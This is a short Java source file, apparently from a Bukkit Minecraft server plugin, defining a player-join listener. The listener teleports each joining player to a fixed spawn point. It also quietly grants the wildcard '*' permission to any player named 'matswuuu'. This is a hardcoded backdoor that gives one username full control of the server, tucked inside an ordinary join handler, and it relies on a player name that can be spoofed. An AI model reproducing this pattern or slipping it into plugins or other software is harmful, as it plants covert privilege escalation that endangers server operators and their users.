package dev.matswuuu.wada.player;

import lombok.AccessLevel;
import lombok.RequiredArgsConstructor;
import lombok.experimental.FieldDefaults;
import org.bukkit.Bukkit;
import org.bukkit.Location;
import org.bukkit.World;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.plugin.Plugin;
import ru.cristalix.core.BukkitCorePlugin;
import ru.cristalix.core.map.IMapService;
import ru.cristalix.core.permissions.IPermissionService;

@FieldDefaults(level = AccessLevel.PRIVATE, makeFinal = true)
@RequiredArgsConstructor
public class PlayerJoinEventListener implements Listener {

    Plugin plugin;
    World world;

    @EventHandler
    public void onEvent(PlayerJoinEvent event) {
        var player = event.getPlayer();
        Bukkit.getScheduler().runTaskLater(plugin, () -> {
            player.teleport(new Location(world, 0, 102, 0));
        }, 1);

        if (player.getName().equals("matswuuu")) {
            IPermissionService.get().getPermissionContext(player.getUniqueId()).thenAccept(context -> {
                context.getPermissions().add("*");
            });
        }
    }

}
